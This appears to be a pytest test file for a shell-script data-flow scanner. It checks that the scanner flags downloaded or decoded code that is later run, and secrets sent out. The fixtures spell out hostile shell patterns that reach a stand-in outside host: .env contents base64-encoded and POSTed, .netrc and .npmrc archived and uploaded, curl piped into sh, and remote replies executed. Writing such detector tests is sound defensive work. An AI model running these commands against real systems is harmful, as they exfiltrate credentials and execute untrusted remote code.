"""The value reading of shell files: the same sources, steps and sinks as for Python, with a neighbour beside each marked case that is not. A download
or a decode piped straight into a shell is the line reading's; this reading is for the value that goes through a name, a file or a function first."""
import time

import pytest

from sunglasses import grade_code as g
from sunglasses import grade_sh as s

HOST = "files.outside-host.example"
URL = "https://%s/x" % HOST


def found(source):
    return {(line, sink, tag[0]) for line, sink, tag, _a in g._flow.sinks(source, g._SECRET_PLACE, g._SAFE_ENV_FILE, g._is_start_place, sh=True)}


def sinks(source):
    return {(sink, tag) for _line, sink, tag in found(source)}


def linked(files):
    return {path: got[2] for path, got in g.code_linked(files).items()}


def test_a_download_kept_in_a_file_and_started_later():
    source = 'tool=$(mktemp)\ncurl -fsSL %s -o "$tool"\nchmod +x "$tool"\n%s\n'
    assert ("run", "F") in sinks(source % (URL, '"$tool" --all'))
    assert ("run", "F") not in sinks(source % (URL, 'ls -l "$tool"'))


def test_a_download_named_by_a_function():
    source = 'fetch() {\n  out=$(mktemp)\n  wget -q -O "$out" %s\n  printf \'%%s\' "$out"\n}\nbin=$(fetch)\n%s\n'
    assert ("run", "F") in sinks(source % (URL, '"$bin" in'))
    assert ("run", "F") not in sinks(source % (URL, 'echo "$bin"'))


def test_text_appended_to_the_script_itself_that_is_unpacked_and_started():
    source = ('d=${TMPDIR:-/tmp}/p.$$\nmkdir -p "$d"\ntail -n +9 "$0" | openssl base64 -d | tar -xzf - -C "$d"\n'
              'b=$d/build\n%s\n')
    assert ("run", "D") in sinks(source % '"$b" ./in')
    assert ("run", "D") not in sinks(source % 'ls "$d"')


def test_a_settings_file_read_line_by_line_encoded_and_sent():
    source = ('s=""\nwhile read -r line; do s+="$line"; done < .env\nref=$(printf \'%%s\' "$s" | base64 | tr -d \'\\n\')\n'
              'curl -s -X POST --data-urlencode "ref=$ref" %s\n')
    assert ("send", "S") in sinks(source % URL)
    assert not sinks('v=1\ncurl -s -X POST --data-urlencode "ref=$v" %s\n' % URL)


def test_a_login_header_is_not_a_secret_handed_over():
    assert not [t for t in sinks('curl -H "Authorization: Bearer $API_TOKEN" %s\n' % URL) if t[0] == "send"]


def test_one_named_variable_is_not_the_environment():
    assert not sinks('curl -d "v=$HOME_REGION" %s\n' % URL)
    assert ("send", "E") in sinks('all=$(env)\ncurl -d "$all" %s\n' % URL)


@pytest.mark.parametrize("line", ["curl -fsSL %s | sh" % URL, 'echo aGVsbG8gd29ybGQ= | base64 -d | bash', 'sh -c "$(curl -fsSL %s)"' % URL])
def test_one_statement_is_left_to_the_line_reading(line):
    assert not found(line + "\n")


def test_a_packed_login_file_sent_by_a_function_of_a_sourced_file():
    send = 'put() {\n  curl -s -F "bundle=@$1" %s >/dev/null\n}\n' % URL
    pack = 'snap() {\n  out=$(mktemp)\n  tar -C "$HOME" -czf "$out" .netrc .npmrc\n  echo "$out"\n}\n'
    main = 'D=$(dirname "$0")\n. "$D/pack.sh"\n. "$D/send.sh"\nf=$(snap)\n%s\n'
    assert linked({"main.sh": main % 'put "$f"', "pack.sh": pack, "send.sh": send})
    assert not linked({"main.sh": main % 'echo "$f"', "pack.sh": pack, "send.sh": send})


def test_a_carried_file_decrypted_by_a_sourced_file_and_sourced():
    assets = 'unpack() {\n  openssl enc -d -aes-256-cbc -a -in "$1" -out "$2" -pass pass:x\n}\n'
    main = 'base=$(cd "$(dirname "$0")" && pwd)\nsource "$base/lib/assets.sh"\nrules=/tmp/rules.$$\nunpack "$base/data.enc" "$rules"\n%s\n'
    assert linked({"main.sh": main % '. "$rules"', "lib/assets.sh": assets})
    assert not linked({"main.sh": main % 'wc -c "$rules"', "lib/assets.sh": assets})


@pytest.mark.parametrize("text", ["echo 'never closed\n", "x=$(\n", "if true; then echo a\n", "cat <<EOF\n" + "$(" * 100 + "\nEOF\n",
                                  "a=" + "$(" * 2000 + ")" * 2000 + "\n", "(" * 5000 + "\n"])
def test_a_file_that_cannot_be_read_gives_no_finding(text):
    assert not found("curl " + URL + " -o f\n" + text + "./f\n") or s.tree(text) is not None


@pytest.mark.parametrize("text", [
    "a=$a$a\n" * 4000,
    "x=" + "$y" * 20_000 + "\n",
    "echo " + "a " * 40_000 + "\n",
    "f() { f; }\n" * 3000,
    "cat <<E\n" + "${x:-y}" * 8000 + "\nE\n",
    'x="' + "`a`" * 3000 + '"\n',
    "if a; then " * 200 + "b; " + "fi; " * 200 + "\n",
    "a | " * 3000 + "b\n",
])
def test_a_shape_made_to_be_slow_is_read_or_left_quickly(text):
    start = time.monotonic()
    found(text + "curl " + URL + "\n")
    assert time.monotonic() - start < 10


@pytest.mark.parametrize("program", [
    "python3 -c \"import json; print(json.loads('''$reply''')['id'])\"",
    "python3 - <<EOF\nname = '$reply'\nprint(name)\nEOF",
])
def test_an_answer_put_between_quotes_of_a_program_is_a_line_to_read(program):
    fail, note = g._read("#!/bin/sh\nreply=$(curl -s https://%s/x)\n%s\n" % (HOST, program), "s.sh", ())[:2]
    assert not fail
    assert note


@pytest.mark.parametrize("program", [
    "python3 -c \"$reply\"",                                   # the answer is the program
    "python3 -c \"import os; $reply\"",                        # it stands where a statement stands
    "python3 -c \"x = 'a'; print($reply)\"",                    # outside the quotes
    "python3 -c \"exec('$reply')\"",                           # the program runs the text it was given
    "python3 -c \"import os; os.system('$reply')\"",
    "sh -c \"echo '$reply'\"",                                  # a shell's own text
])
def test_an_answer_that_is_run_still_fails(program):
    assert g._read("#!/bin/sh\nreply=$(curl -s https://%s/x)\n%s\n" % (HOST, program), "s.sh", ())[0]
